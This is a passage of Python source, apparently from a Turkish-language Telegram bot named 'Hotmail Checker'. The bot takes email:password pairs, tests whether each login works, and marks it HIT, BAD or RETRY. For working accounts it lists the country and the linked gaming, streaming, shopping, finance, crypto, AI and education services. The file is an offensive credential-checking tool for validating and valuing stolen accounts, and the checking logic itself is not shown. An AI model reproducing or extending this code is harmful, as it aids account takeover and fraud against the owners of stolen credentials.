SERVICES_GAMING = {k: v for k, v in SERVICES_ALL.items() if k in [
    "Steam", "Xbox", "PlayStation", "Nintendo", "Epic Games", "EA Sports",
    "Ubisoft", "Activision", "Blizzard", "Riot Games", "Roblox", "Minecraft",
    "Fortnite", "Valorant", "League of Legends", "Apex Legends", "Call of Duty",
    "PUBG", "Free Fire", "Genshin Impact", "Honkai Star Rail", "Mobile Legends",
    "Clash of Clans", "Clash Royale", "Brawl Stars", "Among Us", "Fall Guys",
    "Rocket League", "FIFA", "Madden NFL", "NBA 2K", "GTA V", "Red Dead",
    "The Sims", "Battlefield", "Overwatch", "World of Warcraft", "Hearthstone",
    "Diablo", "Destiny", "Halo", "Counter-Strike", "Dota 2", "Rainbow Six",
    "Assassin's Creed", "Far Cry", "Watch Dogs", "Warframe", "Paladins",
    "Smite", "Rogue Company", "War Thunder", "World of Tanks", "Crossfire",
    "Garena", "Cookie Run", "Candy Crush", "Pokémon GO", "RAID Shadow", "AFK Arena"
]}

SERVICES_STREAMING = {k: v for k, v in SERVICES_ALL.items() if k in [
    "Netflix", "Spotify", "Disney+", "HBO Max", "Amazon Prime", "YouTube Premium",
    "Apple TV+", "Apple Music", "Hulu", "Paramount+", "Peacock", "Discovery+",
    "Crunchyroll", "Funimation", "VRV", "Tidal", "Deezer", "SoundCloud",
    "Pandora", "iHeartRadio", "Audible", "Scribd", "Kindle Unlimited",
    "ESPN+", "DAZN", "Showtime", "Starz", "Cinemax", "Pluto TV", "Tubi",
    "Vudu", "Plex", "Emby", "Jellyfin", "Kodi"
]}

SERVICES_SHOPPING = {k: v for k, v in SERVICES_ALL.items() if k in [
    "Amazon", "eBay", "AliExpress", "Walmart", "Target", "Best Buy", "Newegg",
    "Etsy", "Wish", "Shein", "Temu", "Shopee", "Lazada", "Zalando", "ASOS",
    "Nike", "Adidas", "Zara", "H&M", "Uniqlo", "Forever 21", "Gap", "Old Navy",
    "Macy's", "Nordstrom", "Sephora", "Ulta", "Home Depot", "Lowe's", "IKEA",
    "Wayfair", "Overstock", "Zappos", "Foot Locker", "StockX", "GOAT",
    "Farfetch", "Depop", "Poshmark", "Mercari"
]}

SERVICES_FINANCE = {k: v for k, v in SERVICES_ALL.items() if k in [
    "PayPal", "Venmo", "Cash App", "Zelle", "Stripe", "Square", "Binance",
    "Coinbase", "Kraken", "Crypto.com", "KuCoin", "Bitfinex", "Gemini",
    "Bitstamp", "OKX", "Bybit", "Huobi", "Revolut", "Wise", "Skrill",
    "Neteller", "Payoneer", "WebMoney", "Perfect Money", "Robinhood",
    "eToro", "TD Ameritrade", "Fidelity", "Charles Schwab", "Interactive Brokers"
]}

SERVICES_AI = {k: v for k, v in SERVICES_ALL.items() if k in [
    "ChatGPT", "OpenAI", "Claude AI", "Anthropic", "Google Gemini", "Google Bard",
    "Microsoft Copilot", "Bing AI", "Grok", "Perplexity AI", "DeepSeek", "Poe",
    "Character.AI", "Replika", "Jasper", "Copy.ai", "Writesonic", "Notion AI",
    "Grammarly", "QuillBot", "Midjourney", "DALL-E", "Stable Diffusion",
    "Runway", "ElevenLabs"
]}

SERVICES_EDUCATION = {k: v for k, v in SERVICES_ALL.items() if k in [
    "Udemy", "Coursera", "edX", "Khan Academy", "Skillshare", "LinkedIn Learning",
    "Pluralsight", "DataCamp", "Codecademy", "Duolingo", "Babbel", "Rosetta Stone",
    "Memrise", "Brilliant", "MasterClass", "Domestika", "CreativeLive",
    "Udacity", "FutureLearn", "Niche", "Great Courses Plus"
]}

# --- Telegram Bot Handlers ---
@bot.message_handler(commands=['start', 'help'])
def send_welcome(message):
    bot.reply_to(message, "Merhaba! Hotmail hesaplarını kontrol etmek için buradayım. Kullanım için /check_hotmail komutunu kullanın.")

# --- Telegram Bot Handlers ---

def perform_check(message, services_dict, mode_name):
    try:
        email_password = message.text.strip().split(":")
        if len(email_password) != 2:
            raise ValueError("Yanlış format. Lütfen \'email:password\' formatını kullanın.")
        
        email = email_password[0].strip()
        password = email_password[1].strip()
        
        bot.reply_to(message, f"{mode_name} modunda Hotmail hesabı kontrol ediliyor: {email}...")
        
        check_result = Checker.check_account(email, password)
        
        if check_result["status"] == "HIT":
            token = check_result["token"]
            cid = check_result["cid"]
            
            country = Checker.get_country(token, cid)
            found_services = Checker.check_services(email, password, token, cid, services_dict)
            
            response_text = f"✅ *HIT* - {email}:{password}\n"
            response_text += f"🌍 Ülke: {country}\n"
            if found_services:
                response_text += "🔗 Bağlı Servisler: " + ", ".join(found_services) + "\n"
            else:
                response_text += "🔗 Bağlı Servisler: Bulunamadı\n"
            
            bot.reply_to(message, response_text, parse_mode="Markdown")
        elif check_result["status"] == "BAD":
            bot.reply_to(message, f"❌ *BAD* - {email}:{password}\nHesap bulunamadı veya şifre yanlış.", parse_mode="Markdown")
        else:
            bot.reply_to(message, f"⚠️ *RETRY* - {email}:{password}\nKontrol sırasında bir hata oluştu, lütfen tekrar deneyin.", parse_mode="Markdown")
            
    except ValueError as ve:
        bot.reply_to(message, f"Hata: {ve}\nLütfen doğru formatı kullanın: \'email:password\'")
    except Exception as e:
        bot.reply_to(message, f"Beklenmeyen bir hata oluştu: {e}")

@bot.message_handler(commands=['start', 'help'])
def send_welcome(message):
    bot.reply_to(message, "Merhaba! Hotmail hesaplarını kontrol etmek için buradayım. Kullanabileceğiniz komutlar:\n" \
                             "/check_all - Tüm servisleri kontrol et\n" \
                             "/check_gaming - Oyun platformlarını kontrol et\n" \
                             "/check_social - Sosyal medya platformlarını kontrol et\n" \
                             "/check_streaming - Yayın servislerini kontrol et\n" \
                             "/check_shopping - Alışveriş sitelerini kontrol et\n" \
                             "/check_finance - Finans ve kripto servislerini kontrol et\n" \
                             "/check_ai - Yapay zeka platformlarını kontrol et\n" \
                             "/check_education - Eğitim platformlarını kontrol et\n" \
                             "/check_single <platform_adı> - Belirli bir platformu kontrol et (örn: /check_single Netflix)")

@bot.message_handler(commands=['check_all'])
def request_credentials_all(message):
    msg = bot.reply_to(message, "Lütfen kontrol etmek istediğiniz Hotmail e-posta adresini ve şifresini \'email:password\' formatında gönderin.")
    bot.register_next_step_handler(msg, lambda m: perform_check(m, SERVICES_ALL, "Tüm Servisler"))

@bot.message_handler(commands=['check_gaming'])
def request_credentials_gaming(message):
    msg = bot.reply_to(message, "Lütfen kontrol etmek istediğiniz Hotmail e-posta adresini ve şifresini \'email:password\' formatında gönderin.")
    bot.register_next_step_handler(msg, lambda m: perform_check(m, SERVICES_GAMING, "Oyun Platformları"))

@bot.message_handler(commands=['check_social'])
def request_credentials_social(message):
    msg = bot.reply_to(message, "Lütfen kontrol etmek istediğiniz Hotmail e-posta adresini ve şifresini \'email:password\' formatında gönderin.")
    bot.register_next_step_handler(msg, lambda m: perform_check(m, SERVICES_SOCIAL, "Sosyal Medya"))

@bot.message_handler(commands=['check_streaming'])
def request_credentials_streaming(message):
    msg = bot.reply_to(message, "Lütfen kontrol etmek istediğiniz Hotmail e-posta adresini ve şifresini \'email:password\' formatında gönderin.")
    bot.register_next_step_handler(msg, lambda m: perform_check(m, SERVICES_STREAMING, "Yayın Servisleri"))

@bot.message_handler(commands=['check_shopping'])
def request_credentials_shopping(message):
    msg = bot.reply_to(message, "Lütfen kontrol etmek istediğiniz Hotmail e-posta adresini ve şifresini \'email:password\' formatında gönderin.")
    bot.register_next_step_handler(msg, lambda m: perform_check(m, SERVICES_SHOPPING, "Alışveriş Siteleri"))

@bot.message_handler(commands=['check_finance'])
def request_credentials_finance(message):
    msg = bot.reply_to(message, "Lütfen kontrol etmek istediğiniz Hotmail e-posta adresini ve şifresini \'email:password\' formatında gönderin.")
    bot.register_next_step_handler(msg, lambda m: perform_check(m, SERVICES_FINANCE, "Finans ve Kripto Servisleri"))

@bot.message_handler(commands=['check_ai'])
def request_credentials_ai(message):
    msg = bot.reply_to(message, "Lütfen kontrol etmek istediğiniz Hotmail e-posta adresini ve şifresini \'email:password\' formatında gönderin.")
    bot.register_next_step_handler(msg, lambda m: perform_check(m, SERVICES_AI, "Yapay Zeka Platformları"))

@bot.message_handler(commands=['check_education'])
def request_credentials_education(message):
    msg = bot.reply_to(message, "Lütfen kontrol etmek istediğiniz Hotmail e-posta adresini ve şifresini \'email:password\' formatında gönderin.")
    bot.register_next_step_handler(msg, lambda m: perform_check(m, SERVICES_EDUCATION, "Eğitim Platformları"))

@bot.message_handler(commands=['check_single'])
def request_credentials_single(message):
    try:
        command_parts = message.text.split(maxsplit=1)
        if len(command_parts) < 2:
            bot.reply_to(message, "Lütfen kontrol etmek istediğiniz platformu belirtin. Örn: /check_single Netflix")
            return
        
        platform_name = command_parts[1].strip()
        if platform_name not in SERVICES_ALL:
            bot.reply_to(message, f"Üzgünüm, \'{platform_name}\' platformu desteklenmiyor veya yanlış yazılmış olabilir.")
            return
        
        single_service_dict = {platform_name: SERVICES_ALL[platform_name]}
        msg = bot.reply_to(message, f"Lütfen kontrol etmek istediğiniz Hotmail e-posta adresini ve şifresini \'email:password\' formatında gönderin. (Platform: {platform_name})")
        bot.register_next_step_handler(msg, lambda m: perform_check(m, single_service_dict, f"Tek Platform ({platform_name})"))
    except Exception as e:
        bot.reply_to(message, f"Beklenmeyen bir hata oluştu: {e}")

# Start the bot
print("Telegram Hotmail Checker Bot başlatılıyor...")
bot.polling(none_stop=True)
